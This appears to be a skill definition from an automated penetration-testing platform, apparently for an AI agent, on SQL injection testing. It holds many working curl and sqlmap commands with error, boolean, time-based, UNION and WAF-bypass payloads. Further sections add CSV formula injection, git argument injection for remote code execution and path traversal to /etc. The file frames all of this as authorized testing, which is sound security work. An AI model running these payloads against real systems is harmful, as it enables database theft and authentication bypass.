---
skill_id: skill.family.sqli
name: SQL Injection (SQLi)
version: 1.2.0
category: vulnerability_testing
family_id: sqli
phase_ids:
- P04
- P10
- P16
- P17
status: approved
supported_target_types:
- url
- subdomain
- domain
risk_level: high
noise_level: medium
requires_authorization: true
required_tools:
- nuclei-sqli
- sqlmap
optional_tools:
- wapiti
- dalfox
fallback_tools:
- wapiti
- dalfox
evidence_required:
- request_response_pair
- validation_signal
exit_criteria:
  minimum_tools_attempted: 1
  minimum_evidence_items: 1
  validator_required: true
retry_policy:
  max_attempts: 2
  change_payload_on_retry: true
attack_chain_opportunities: []
allowed_execution_modes:
- safe_validation
- controlled_pentest
safety_rules:
  destructive_payloads_allowed: false
  scope_guard_required: true
smell_rules:
- id: sqli-error-smell
  when_text: sql syntax|mysql_|pg_query|ORA-\d{4}|sqlite3?\.|odbc.*error|unclosed quotation
  tool: nuclei-sqli
  target_kind: url
  max_items: 1
  note: Erro de banco refletido na resposta — confirmar com templates sqli no endpoint exato
legacy_skill_ids:
- skill.sqli_testing
- skill.vuln.sqli
aliases:
- sqli
- sql injection
- sqlinjection
- blind sql
- time based sql
- graphql sqli
- order by injection
source_report_ids: []
changelog:
- version: 1.2.0
  date: '2026-11-24'
  change: smell_rules no frontmatter — erro de banco refletido dispara follow-up nuclei-sqli via opportunity_engine
  requires_human_review: false
- version: 1.0.0
  date: '2026-11-24'
  change: Unificação na família canônica sqli (skill.family.*), derivada de test_families.py
  requires_human_review: false
---
# Objective

SQL Injection (SQLi) — Resposta condicional booleana/baseada em tempo, ou erro SQL reproduzível.

Família canônica `sqli` (registro: `backend/app/services/test_families.py`).
IDs legados que creditam esta família: `skill.sqli_testing`, `skill.vuln.sqli`.

# When To Use

- Fase(s) primária(s): P10, P17
- Fases relacionadas: P04, P10, P16, P17
- Gatilhos/aliases: sqli, sql injection, sqlinjection, blind sql, time based sql, graphql sqli, order by injection

# Preconditions

- Superfície correspondente descoberta nas fases de recon (P01–P09)
- Autorização de teste ativo conforme `safety_rules`
- Ferramentas da família disponíveis no runner: `nuclei-sqli`, `sqlmap`

# Execution Strategy

1. UNION-based: enumerar colunas via ORDER BY, depois UNION SELECT com marcadores
2. time-based: ' AND SLEEP(3)-- - quando booleano é invisível
3. error-based: ' AND EXTRACTVALUE(1,CONCAT(0x7e,version()))-- - (MySQL)

# Tool Mapping

| Tool | Purpose | When |
|------|---------|------|
| nuclei-sqli | templates de detecção | stage 1 |
| sqlmap | PROVA MÍNIMA = mapeamento de tabelas (--tables) | stage 2 |

# Payload Candidates

- `' AND 1=1-- -`
- `' AND 1=2-- -`
- `' ORDER BY 1-- -`

# Expected Evidence

| Evidence Type | Description | Required |
|--------------|-------------|---------|
- strong: mapeamento de tabelas/colunas executado
- strong: booleano consistente com diferença de CONTEÚDO
- strong: erro SQL refletido
- weak: WAF block page
- weak: delta de tamanho isolado

Política de evidência: sqli: sem mapeamento de tabelas ou exploração demonstrável = não promove

# Validation Logic

- **Sinal de confirmação**: Resposta condicional booleana/baseada em tempo, ou erro SQL reproduzível.
- **Método seguro**: Confirmar injeção e MAPEAR estrutura (dbs/tabelas) — NUNCA extrair conteúdo.
- **Ferramentas de confirmação**: `sqlmap`, `nuclei-sqli`

Status: `validated` somente com o sinal forte; evidência fraca = `candidate`;
ausência de superfície = `not_applicable` (nunca silêncio).

# Retry Strategy

- Tentativa 1: ferramenta primária da família
- Tentativa 2: fallback com encoding/payload alternativo (ver pack operacional)

# Post-Execution Updates

```json
{
  "cross_phase_memory.sqli": ["<achados da família>"],
  "phase_ledger.<fase>.status": "completed|partial|blocked",
  "family": "sqli"
}
```

# Changelog

### 1.1.0
- Consolidado o conteúdo detalhado das skills legadas (skill.sqli_testing, skill.vuln.sqli, skill.vuln.sql_injection) nesta família.

### 1.0.0
- Source: unificação de nomenclatura (skill.family.*) — registro canônico de famílias
- Approved by: platform
- Approved at: 2026-11-24T00:00:00Z

## Técnicas Detalhadas (Consolidado das Skills Legadas)

### skill.sqli_testing — SQL Injection Testing

> Fonte: `skills/vulnerability_testing/sqli_testing.md` (superseded_by skill.family.sqli)

### Objective

Test SQL injection hypotheses using low-impact probes, response comparison and false-positive controls. Covers error-based, boolean-blind, time-based, UNION-based detection. Data extraction requires human review — validation stops at confirming injection exists.

### When To Use

Use when parameters influence database-backed lookup, filtering, sorting or authentication behavior. Target parameters: `id`, `search`, `q`, `filter`, `category`, `sort`, `order`, `username`, `email`, `product_id`.

Also check:
- Login forms (username/password fields)
- Search boxes
- REST API path parameters (`/api/users/1337`)
- JSON body parameters in POST/PUT requests
- Cookie values used in database queries
- HTTP headers like `X-Forwarded-For`, `User-Agent`, `Referer` (when logged/filtered)

### Preconditions

- The endpoint and parameter are in scope.
- Payloads are non-destructive (no `DROP`, `DELETE`, `UPDATE` without human review).
- Data extraction requires explicit human review authorization.

### Offensive Reasoning

- O que essa descoberta pode permitir? Data access, auth bypass, or query manipulation.
- Isso pode gerar pivo? Yes, database output can expose credentials or tokens.
- Isso pode expor credenciais? Potentially, but extraction requires human review.
- Isso pode aumentar superficie? Yes, it identifies database-backed parameters.
- Isso pode virar attack path? Yes, SQLi can chain to credential exposure and ATO.

### Execution Strategy

**HOW to establish baseline:**
```bash
### Normal request — record status, body length, content
curl -s "https://target.com/products?id=1" \
  -H "Authorization: Bearer TOKEN" \
  -w "\nSTATUS: %{http_code} SIZE: %{size_download}\n" \
  -o /tmp/baseline.txt
BASELINE_SIZE=$(wc -c < /tmp/baseline.txt)
```

**HOW to test error-based injection:**
```bash
### Single quote — triggers syntax error in most databases
curl -s "https://target.com/products?id=1'" \
  -H "Authorization: Bearer TOKEN" \
  -w "\nSTATUS: %{http_code} SIZE: %{size_download}\n" | head -20
### Signals: "You have an error in your SQL syntax", "ORA-", "PG::", "SQLite:", "ODBC", "JDBC"
### 500 with database error = error-based SQLi confirmed

### Double quote (for MSSQL/SQLite double-quote strings)
curl -s "https://target.com/products?id=1\"" \
  -H "Authorization: Bearer TOKEN" \
  -w "STATUS: %{http_code}\n" | head -5
```

**HOW to test boolean-blind injection:**
```bash
### Boolean TRUE (should match the legitimate record)
curl -s "https://target.com/products?id=1 AND 1=1--" \
  -w "STATUS: %{http_code} SIZE: %{size_download}\n" \
  -o /tmp/bool_true.txt

### Boolean FALSE (should return empty/different result)
curl -s "https://target.com/products?id=1 AND 1=2--" \
  -w "STATUS: %{http_code} SIZE: %{size_download}\n" \
  -o /tmp/bool_false.txt

### Compare sizes:
TRUE_SIZE=$(wc -c < /tmp/bool_true.txt)
FALSE_SIZE=$(wc -c < /tmp/bool_false.txt)
echo "TRUE size: $TRUE_SIZE | FALSE size: $FALSE_SIZE | Baseline: $BASELINE_SIZE"
### TRUE ≈ baseline (product returned) AND FALSE < baseline (no product) = BOOLEAN BLIND confirmed

### Negative control: inject that should NOT change behavior
curl -s "https://target.com/products?id=1 AND 'a'='a'--" \
  -w "STATUS: %{http_code} SIZE: %{size_download}\n" \
  -o /tmp/bool_control.txt
### Should match baseline size
```

**HOW to test time-based injection:**
```bash
### Baseline timing first (3 measurements)
for i in {1..3}; do
  time curl -s "https://target.com/products?id=1" -o /dev/null
done

### MySQL: SLEEP()
time curl -s "https://target.com/products?id=1 AND SLEEP(5)--" -o /dev/null
### PostgreSQL: pg_sleep()
time curl -s "https://target.com/products?id=1; SELECT pg_sleep(5)--" -o /dev/null
### MSSQL: WAITFOR DELAY
time curl -s "https://target.com/products?id=1; WAITFOR DELAY '0:0:5'--" -o /dev/null

### Signal: ~5s additional delay compared to baseline (run 2x to confirm consistency)
### Negative control: SLEEP(0) should NOT add delay
time curl -s "https://target.com/products?id=1 AND SLEEP(0)--" -o /dev/null
```

**HOW to test UNION-based injection:**
```bash
### Step 1: Determine column count via ORDER BY
for i in 1 2 3 4 5 6 7 8 9 10; do
  status=$(curl -s -o /dev/null -w "%{http_code}" \
    "https://target.com/products?id=1 ORDER BY $i--")
  echo "ORDER BY $i: $status"
  # When i exceeds column count: error or empty result
done

### Step 2: UNION SELECT with NULL values (safe — no data extraction)
curl -s "https://target.com/products?id=-1 UNION SELECT NULL,NULL,NULL--" \
  -w "STATUS: %{http_code} SIZE: %{size_download}\n" | head -5
### If size changes or different response: UNION is working

### Step 3: Identify string columns (which column appears in output)
curl -s "https://target.com/products?id=-1 UNION SELECT 'SQLI_MARKER',NULL,NULL--" \
  | grep "SQLI_MARKER"
### If marker appears: UNION-based injection confirmed and string column identified
```

**HOW to use sqlmap (safe, read-only):**
```bash
### Detect injection points only (no extraction)
sqlmap -u "https://target.com/products?id=1" \
  --cookie "session=YOUR_SESSION_COOKIE" \
  --batch \
  --level=2 \
  --risk=1 \
  --technique=BEUST \
  --output-dir=/tmp/sqlmap_output/ \
  --no-cast \
  2>&1 | tee /tmp/sqlmap_results.txt

### Look for: "Parameter 'id' appears to be 'X' injectable"
### Do NOT use --dump, --passwords, --tables for automated evidence collection
### Data extraction requires human review

### For POST parameters:
sqlmap -u "https://target.com/login" \
  --data="username=test&password=test" \
  --batch --level=2 --risk=1 \
  --technique=BEUST
```

**HOW to test JSON body parameters:**
```bash
### SQLi in JSON body (API endpoints)
curl -s -X POST "https://target.com/api/search" \
  -H "Authorization: Bearer TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"query": "test'"'"'"}' \
  -w "\nSTATUS: %{http_code}\n" | head -10
### SQL syntax error in JSON context = SQLi possible

### Boolean test in JSON
curl -s -X POST "https://target.com/api/search" \
  -H "Authorization: Bearer TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"query": "test AND 1=1-- "}' \
  -w "\nSTATUS: %{http_code} SIZE: %{size_download}\n" | head -5
```

### Tool Mapping

- curl: controlled HTTP probes and response comparison.
- sqlmap: automated injection detection (read-only, no dump).
- manual_http_probe: fallback for complex sessions.

### Payload Candidates

Error-based probes:
```
'         (single quote — universal first probe)
''        (escaped quote — no error = quote context)
"         (double quote — MSSQL/SQLite)
\         (backslash — MySQL escape character)
```

Boolean probes:
```
AND 1=1-- (true — should return same as baseline)
AND 1=2-- (false — should return empty/different)
OR 1=1--  (always-true — may return all records)
```

Time-based probes:
```
AND SLEEP(5)--        MySQL
; SELECT pg_sleep(5)-- PostgreSQL
; WAITFOR DELAY '0:0:5'-- MSSQL
AND 1=1 RLIKE SLEEP(5)-- MySQL WAF bypass
```

Comment variants (WAF bypass):
```
--  (MySQL, MSSQL standard comment)
###   (MySQL hash comment — URL encode as %23)
/**/  (C-style comment — whitespace bypass)
/*!  ... */  (MySQL version-specific conditional)
```

### MCP Execution Requirements

Compile the `curl` execution through MCP and persist raw output paths.

### Expected Evidence

- `baseline_request_response`: original request — status, size, content snippet.
- `probe_payload`: exact injection string used (`' AND 1=1--`).
- `probe_response`: status, size, content — compared to baseline.
- `boolean_false_response`: size/content when condition is FALSE — must differ from TRUE.
- `negative_control`: inert payload that should NOT trigger injection.
- `database_type`: identified from error message or behavior (`MySQL`, `PostgreSQL`, `MSSQL`, `SQLite`, `Oracle`).
- `data_extraction_blocked`: explicit statement that no `--dump`, extraction, or data read was performed.

**HOW to confirm injection (not false positive):**
- Boolean: TRUE response ≈ baseline AND FALSE response ≠ baseline (different size/content).
- Error-based: database error message contains engine-specific text (not generic 500).
- Time-based: SLEEP(5) adds ~5s consistently; SLEEP(0) matches baseline.
- NOT confirmed: generic 500 error without database-specific text; WAF block.

### Validation Logic

Validated requires reproducible, parameter-specific behavior with negative controls:

1. **Establish baseline**: record status, size, content for normal input.
2. **Error probe**: send `'` — does it produce a database-specific error?
3. **Boolean pair**: TRUE (`AND 1=1--`) and FALSE (`AND 1=2--`) — do they differ in response size?
4. **Negative control**: inert variant (`AND 'x'='y'` — same syntax, false condition) — does it produce the same as FALSE?
5. **Time-based** (if needed): `SLEEP(5)` vs baseline — consistent timing delta.
6. **Database identification**: what engine-specific syntax works?

Status decisions:
- `validated`: Reproducible boolean difference OR database error message OR timing delta confirmed (with baseline and SLEEP(0) control).
- `partial`: Single error or timing signal but negative control not captured; OR WAF may be masking the signal.
- `inconclusive`: Generic 500/400 with no database text; timing jitter inconsistent; responses all identical.
- `blocked`: Extraction payload required to confirm; human review needed.

### Retry Strategy

Change payload family, encoding, content type, timeout and headers:
- If `'` causes WAF block: try `%27`, `%2527`, `\'`, `''`
- If space is blocked: use `/**/` or `%09` (tab) as whitespace
- If `--` comment is blocked: try `#` (MySQL) or `/*`
- If POST body: try same payloads in URL params and vice versa
- For JSON: try single quote inside string value, outside string (JSON schema break)

#### reddelexc Techniques (2.1.0)

##### GraphQL Parameter SQL Injection
GraphQL resolvers may concatenate user-supplied values directly into SQL:
```bash
### Test: inject into GraphQL variable value
curl -sS -X POST 'https://target.com/graphql'   -H 'Content-Type: application/json'   -d '{"query": "query { submissions(uuid: "\"OR 1=1--") { id title } }"}'
### Boolean pair test: uuid that exists vs uuid='' OR 1=1--
```
Known: `embedded_submission_form_uuid` parameter on HackerOne — time-based blind injection.

##### CSV Export / JSON Injection (GSA government 694 upvotes)
When user input appears in CSV exports or JSON-to-CSV conversion:
```
### Inject formula in a user-controlled field
First Name: =CMD|'/C calc.exe'!A0
### Or for JSON-to-CSV: inject separator characters
Name: John","admin","true
```
Test: submit the payload in any user profile field, then export/download CSV.

##### SQLite JDBC Driver Exploitation via File Upload
If the app accepts SQLite database file uploads and connects to them via JDBC:
```
jdbc:sqlite:path/to/uploaded/malicious.db
```
Craft a SQLite file that triggers RCE via custom functions or triggers. Requires Java JDBC driver present.

##### SQLi in ORDER BY / GROUP BY (Starbucks $25k)
```bash
### ORDER BY is not parameterisable in most ORMs — often concatenated directly
curl -sS 'https://target.com/api/records?sort=name%3B+SELECT+SLEEP(5)--'
### Time-based: sort=id)+SLEEP(5)--
```

#### codebygk Techniques (3.0.0)

##### Git-Based Command Injection Leading to RCE (GitLab — $33,510 each)
Git flag injection via user-controlled repository URLs or import paths:
```bash
### Pattern: application passes user-controlled input to git commands without sanitization
### GitLab BulkImports: DecompressedArchiveSizeValidator path injection
### GitLab GitHub import: user-controlled repo URL → git clone argument injection

### Test 1: repository URL with git flags
MALICIOUS_URL="https://github.com/legit/repo --upload-pack=id"
curl -s -X POST "https://target.com/api/v4/projects/import" \
  -H "PRIVATE-TOKEN: $TOKEN" \
  -d "path=test&import_url=$MALICIOUS_URL"

### Test 2: bulk import path traversal
curl -s -X POST "https://target.com/api/v4/bulk_imports" \
  -H "PRIVATE-TOKEN: $TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"configuration":{"url":"https://gitlab.com","access_token":"token"},"entities":[{"source_full_path":"../../../etc","destination_name":"test","destination_namespace":"test","migrate_projects":true}]}'
### Error message leaking path = traversal confirmed
```

##### CSV/JSON Injection Attacks
Exported data that includes user-controlled values can execute formulas:
```bash
### Test: inject CSV formula in any user-controlled field that appears in exports
### Common fields: username, display name, company name, address
curl -s -X PATCH "https://target.com/api/profile" \
  -H "Authorization: Bearer $TOKEN" \
  -d '{"display_name":"=cmd|'"'"'/C calc'"'"'!A0"}'
### Then trigger export: GET /api/export/users.csv
### Open CSV in Excel → formula executes → CSV injection confirmed
### JSON injection: {"key":"value\","injected_key":"injected_value"}
```

### Chaining Opportunities

- SQLi authentication bypass → admin access.
- SQLi credential table access → credential reuse → ATO.
- SQLi to read application config → DB connection strings.
- SQLi + file write (`INTO OUTFILE`) → webshell (human review required).

### False Positive Controls

- Baseline comparison is mandatory — size difference alone is weak without content context.
- Negative control payload is required — `AND 1=1` working without `AND 1=2` failing means it's a different issue.
- Repeatability: run the boolean pair twice to confirm consistency.

### Post-Execution Updates

Update offensive_state, cross_phase_memory, hypothesis_engine, attack_path_engine and phase_ledger.

#### Changelog

##### 3.0.0
- Source: codebygk/hackerone-bug-bounty-reports
- Change type: technique_enrichment
- Added: Git flag injection via import URL → RCE (GitLab $33.5k×2), CSV/JSON injection in exported data fields.
- Approved by: human_review
- Approved at: 2026-05-25T00:00:00Z

##### 2.1.0
- Source: reddelexc/hackerone-reports
- Change type: technique_enrichment
- Added: GraphQL parameter SQLi (H1 embedded_submission_form_uuid), CSV/JSON injection (GSA 694 upvotes), SQLite JDBC exploitation, ORDER BY injection from reddelexc TOPSQLI.
- Approved by: human_review
- Approved at: 2026-05-25T00:00:00Z

##### 2.0.0
- Source: hackerone-tops-reports-2026-05-20
- Change type: major_improvement
- Added learning: Specific boolean/time-based/error-based/UNION curl commands, sqlmap safe detection command (no --dump), database type fingerprinting, JSON body injection, comment variants for WAF bypass, baseline+boolean+negative control three-way comparison methodology.
- Approved by: human_review
- Approved at: 2026-05-20T00:00:00Z

##### 1.0.0
- Source: manual-seed-sqli-001
- Change type: initial_skill
- Approved by: human_review
- Approved at: 2026-05-20T00:00:00Z

### skill.vuln.sqli — SQL Injection Testing

> Fonte: `skills/vulnerability_testing/sqli.md` (superseded_by skill.family.sqli)

### Objective

Identify and confirm SQL injection vulnerabilities in web application parameters. Focus on error-based, boolean-blind, and time-based detection. Do NOT perform full database dumps unless explicitly requested and authorized — confirm the vulnerability with minimal payloads, then document the injection point for the report.

### When To Use

Select this skill when:
- `cross_phase_memory.parameters` contains GET/POST parameters from P04
- Active hypotheses include `xss_sqli_candidate_parameter`
- Phase P12 is the current `current_pentest_phase_id`
- Target has database-backed functionality (login, search, data retrieval, sorting, filtering)
- Reports mention SQL error messages in responses, or SQLi in specific parameter types
- GraphQL parameters are passed to SQL queries (GraphQL-SQLi hybrid)

Do NOT use when:
- No parameters are known from P04
- Target appears to be a static site
- Authorization scope excludes injection testing

### Preconditions

- HTTP parameters from P04 parameter discovery
- Authorization explicitly includes injection testing
- sqlmap available in Kali container

### Offensive Reasoning

SQL injection is often the fastest path to credential extraction and privilege escalation. A pentester thinks:

- "Is the login form vulnerable to `' OR '1'='1`? That bypasses authentication entirely."
- "Does the search parameter reflect unsanitized input in an error message (error-based)?"
- "Is the `id=` parameter vulnerable to boolean-blind injection? I can enumerate the DB without error visibility."
- "If the DB user has FILE privileges, I can read `/etc/passwd` or write a webshell."
- "Is there a `UNION SELECT` opportunity to extract other table data?"
- "Are there ORDER BY injections? Changing `?sort=name` to `?sort=name;SLEEP(5)--`."
- "Is there second-order injection? Stored in one step, executed in another (e.g., username stored then used in a query)."
- "Are HTTP headers (User-Agent, Referer, Cookie values) passed to the database?"
- "Does the GraphQL `filter` parameter pass directly to a SQL WHERE clause?"

Priority injection points (from HackerOne TOPSQLI):
1. Login forms (auth bypass + credential extraction)
2. Search/filter parameters (data extraction)
3. ID and ordering parameters (enumeration + timing)
4. HTTP headers: `User-Agent`, `X-Forwarded-For`, `Referer`, `Cookie` values
5. GraphQL variables passed to backend SQL
6. Excel/CSV export feature parameters
7. Second-order: username/email stored then used in queries

### Execution Strategy

**HOW to run sqlmap safely (detection only, no dump):**
```bash
### Step 1: Basic detection with minimal footprint
sqlmap -u "https://target.com/search?q=test" \
  --level=1 --risk=1 \
  --technique=BET \
  --batch \
  --random-agent \
  --output-dir=/tmp/sqlmap_output \
  2>&1 | tee sqlmap_run1.txt

### Step 2: If injection found, extract DB info only (not tables/data)
sqlmap -u "https://target.com/search?q=test" \
  --technique=BET \
  --batch \
  --current-db \
  --current-user \
  --hostname \
  --output-dir=/tmp/sqlmap_output

### Step 3: POST parameter injection
sqlmap -u "https://target.com/login" \
  --data "username=admin&password=test" \
  --level=2 --risk=1 \
  --technique=BET \
  --batch \
  --output-dir=/tmp/sqlmap_output
```

**HOW to interpret sqlmap output:**
```
### sqlmap output signals — what they mean:
### "[INFO] GET parameter 'id' appears to be 'AND boolean-based blind' injectable"
### → Boolean blind injection confirmed on 'id' parameter

### "[INFO] heuristic (basic) test shows that GET parameter 'q' might be injectable (possible DBMS: 'MySQL')"
### → Heuristic, not confirmed — needs follow-up with --technique=BET

### "[WARNING] GET parameter 'q' does not seem to be injectable"
### → Not injectable at level=1; retry with --level=3 or tamper scripts

### "[INFO] the back-end DBMS is MySQL"
### → Database fingerprinted — this alone is weak evidence; needs confirmed injection

### "[CRITICAL] all tested parameters do not appear to be injectable"
### → No injection found at current level/risk/technique settings
```

**HOW to test HTTP header injection:**
```bash
### Test User-Agent injection
sqlmap -u "https://target.com/" \
  --level=3 \
  --risk=2 \
  -p "User-Agent" \
  --random-agent \
  --technique=T \
  --batch \
  --output-dir=/tmp/sqlmap_headers

### Test all headers at once
sqlmap -u "https://target.com/" \
  --level=5 \
  --risk=2 \
  --technique=BET \
  --batch \
  --output-dir=/tmp/sqlmap_headers
### Level 5 includes User-Agent, Referer, Host headers
```

**HOW to test second-order SQL injection:**
```bash
### Second-order: payload is stored in step 1, triggered in step 2
### Step 1: Store the payload (e.g., in username during registration)
curl -s -X POST "https://target.com/register" \
  -d "username=admin'--&password=test123" \
  | tee second_order_step1.txt

### Step 2: Trigger the injection (e.g., profile page that uses username in a query)
curl -s "https://target.com/profile" \
  -H "Cookie: session=SESSION_AFTER_LOGIN" \
  | tee second_order_step2.txt
### Look for SQL error messages or different data in step 2

### sqlmap second-order:
sqlmap -u "https://target.com/profile" \
  --second-url "https://target.com/profile" \
  --data "username=test" \
  --technique=E \
  --batch
```

**HOW to test GraphQL SQLi:**
```bash
### Test GraphQL filter/search parameters for SQL injection
for payload in "test' AND 1=1 --" "test' AND 1=2 --" "test' AND SLEEP(3) --"; do
  time=$(curl -s -w "%{time_total}" -o /dev/null \
    -X POST "https://target.com/graphql" \
    -H "Content-Type: application/json" \
    -H "Authorization: Bearer TOKEN" \
    -d "{\"query\":\"{ users(filter: \\\"$payload\\\") { id } }\"}")
  echo "Payload: '$payload' → Time: ${time}s"
done
### If AND SLEEP(3) payload takes 3+ seconds more than others: time-based SQLi confirmed
```

**HOW to test ORDER BY injection (blind):**
```bash
### If parameter controls sort order
### Baseline: expected sort
curl -s "https://target.com/api/items?sort=name" | jq '.[0].name'

### Injection: SLEEP via ORDER BY
time curl -s "https://target.com/api/items?sort=name;SLEEP(3)--" -o /dev/null
### If takes 3+ extra seconds: ORDER BY injection (time-based)

### Boolean via ORDER BY column index
curl -s "https://target.com/api/items?sort=1"   # sort by column 1
curl -s "https://target.com/api/items?sort=1337" # sort by non-existent column
### Different responses or errors indicate ORDER BY injection point
```

### Tool Mapping

| Tool | Purpose | When |
|------|---------|------|
| sqlmap | Automated SQLi detection + extraction | Always first |
| ghauri | Advanced SQLi with WAF bypass | When sqlmap blocked by WAF |
| wapiti | Web app scanner including SQLi | Fallback/supplementary |

### Payload Candidates

Detection payloads (safe, low-risk):
```sql
-- Error-based detection
'
''
`)
')) 
' AND 1=1 --
' AND 1=2 --

-- Boolean blind
' AND 1=1 --   (true condition — same response as baseline)
' AND 1=2 --   (false condition — different response)

-- Time-based (use sparingly — causes delays, confirm with SLEEP(0) baseline)
' AND SLEEP(5) --
'; WAITFOR DELAY '0:0:5' --   (MSSQL)
' AND pg_sleep(5) --           (PostgreSQL)

-- Error-based (triggers verbose error message)
' AND EXTRACTVALUE(1,CONCAT(0x7e,VERSION())) --  (MySQL)
' AND 1=CONVERT(int,(SELECT TOP 1 TABLE_NAME FROM INFORMATION_SCHEMA.TABLES)) --  (MSSQL)

-- UNION detection (blind column count)
' ORDER BY 1 --
' ORDER BY 2 --
' ORDER BY 100 --   (error when exceeds column count)
```

Tamper scripts for WAF bypass:
```
space2comment   -- replaces spaces with /**/
between         -- replaces > with BETWEEN x AND y
charencode      -- URL-encodes characters
randomcase      -- randomizes letter casing (MySql → mYsql)
equaltolike     -- replaces = with LIKE
base64encode    -- encodes in base64 (some WAFs miss this)
```

### MCP Execution Requirements

```json
{
  "mcp_request_id": "mcp_P12_sqlmap",
  "phase_id": "P12",
  "skill_id": "skill.vuln.sqli",
  "tool_name": "sqlmap",
  "profile": "sqlmap_basic",
  "target": "{{injectable_url}}",
  "arguments": {
    "level": 1,
    "risk": 1,
    "batch": true,
    "technique": "BET",
    "current_db": true,
    "current_user": true,
    "timeout": 30
  },
  "expected_evidence": ["injection_point_confirmed", "database_type", "vulnerability_proof"]
}
```

### Expected Evidence

| Evidence Type | Description | Required | HOW to collect |
|--------------|-------------|---------|----------------|
| `injection_point_confirmed` | Parameter + payload that triggered injection | Yes | sqlmap output line: "parameter X appears to be injectable" |
| `database_type` | DBMS type and version (MySQL, MSSQL, PostgreSQL...) | Yes | sqlmap output: "the back-end DBMS is MySQL 8.x" |
| `vulnerability_proof` | HTTP request/response showing injection signal | Yes | sqlmap `--proxy` output or raw request/response pair |
| `injection_technique` | boolean-blind / error-based / time-based / union | Yes | From sqlmap output or manual test |
| `db_user` | Database user running the application | If confirmed | `--current-user` output |
| `current_db` | Database name the app connects to | If confirmed | `--current-db` output |
| `waf_evasion_used` | Tamper scripts that bypassed WAF | If WAF present | `--tamper` values that worked |
| `second_order_trigger` | The step that triggered second-order injection | If second-order | Two-step request/response pair |

**HOW to confirm SQLi (not just heuristic):**
- Boolean: two distinct responses for `AND 1=1 --` vs `AND 1=2 --` with same session/parameters.
- Time-based: `SLEEP(5)` takes 5+ extra seconds vs `SLEEP(0)` baseline (test 3x to eliminate network jitter).
- Error-based: response contains DB error mentioning SQL syntax or DBMS name.
- sqlmap confirms with: `[INFO] the back-end DBMS is MySQL` — NOT just heuristic warning.

**FALSE POSITIVE for time-based**: Slow server can cause false positives. Always test `SLEEP(0)` as baseline and require 3x the SLEEP delay as minimum evidence.

### Validation Logic

**HOW to validate — step by step:**

1. **Baseline**: Send the original parameter value — record status, response size, and timing.
2. **Detection**: Send detection payload (`' AND 1=1 --` or `' AND SLEEP(5) --`).
3. **Confirm**: Send the inverse (`' AND 1=2 --` or `' AND SLEEP(0) --`) to verify the difference is injection-caused.
4. **DBMS fingerprint**: sqlmap should identify the DBMS. This confirms it's SQL, not a generic application error.
5. **Minimal data extraction**: `--current-db --current-user` to confirm depth of access.

Status decisions:
- `validated`: sqlmap confirms injection with DBMS type identified AND at least one technique confirmed (BET). Requires sqlmap's definitive confirmation message.
- `partial`: Heuristic signals (different response sizes, one-time timing anomaly) but sqlmap could not confirm definitively.
- `inconclusive`: All parameters rejected WAF or returned same responses; no injection signal.
- `blocked`: Authorization doesn't include injection; target is too slow for time-based confirmation; WAF blocks all attempts even with tampers.

### Retry Strategy

Attempt 1: `sqlmap --level=1 --risk=1 --technique=BET`

Attempt 2 (WAF blocking / no results):
- Add tamper scripts: `--tamper=space2comment,between,charencode`
- Increase level to 3, risk to 2
- Test HTTP headers: `--level=5`
- Switch to `ghauri` if sqlmap repeatedly fails
- For second-order: use `--second-url`
- Log: "sqlmap_waf_detected, tamper_added, fallback=ghauri"

### Chaining Opportunities

| Signal | Creates Hypothesis | Feeds Skill |
|--------|-------------------|------------|
| SQLi confirmed + `FILE` privilege | `rce_via_sqli_outfile` | `vulnerability_testing/auth_bypass.md` |
| Credential hashes extracted | `credential_reuse_candidate` | `vulnerability_testing/auth_bypass.md` |
| Admin credentials in DB | `admin_auth_bypass_via_creds` | `vulnerability_testing/auth_bypass.md` |
| `sa` or `root` DB user | `high_privilege_db_access` | `attack_chains/exposed_git_to_credential_leak.md` |
| Second-order injection path | `second_order_sqli_candidate` | (retry with stored payload test) |
| GraphQL SQLi | `graphql_sqli_chain` | `vulnerability_testing/graphql.md` |

### Post-Execution Updates

```json
{
  "vulnerabilidades_encontradas": ["<SQLi finding with injection_point, db_type, evidence>"],
  "cross_phase_memory.sqli_findings": ["<injectable URL+param pairs>"],
  "active_hypotheses": ["<per chaining signal>"],
  "attack_paths": ["<if DB credentials or FILE privilege found>"],
  "phase_ledger.P12.status": "completed|partial|blocked",
  "phase_ledger.P12.evidence_ids": ["<evidence_id>"],
  "pentest_phase_index": 12
}
```

#### Changelog

##### 2.0.0
- Source: hackerone-tops-reports-2026-05-20
- Change type: major_improvement
- Added learning: Second-order injection, HTTP header injection, GraphQL SQLi, ORDER BY blind injection, Excel export injection, HOW to interpret sqlmap output, FALSE POSITIVE controls for time-based from TOPSQLI.
- Added: exact sqlmap commands per scenario, tamper script catalog, HOW to confirm each technique, second-order two-step methodology.
- Approved by: human_review
- Approved at: 2026-05-20T00:00:00Z
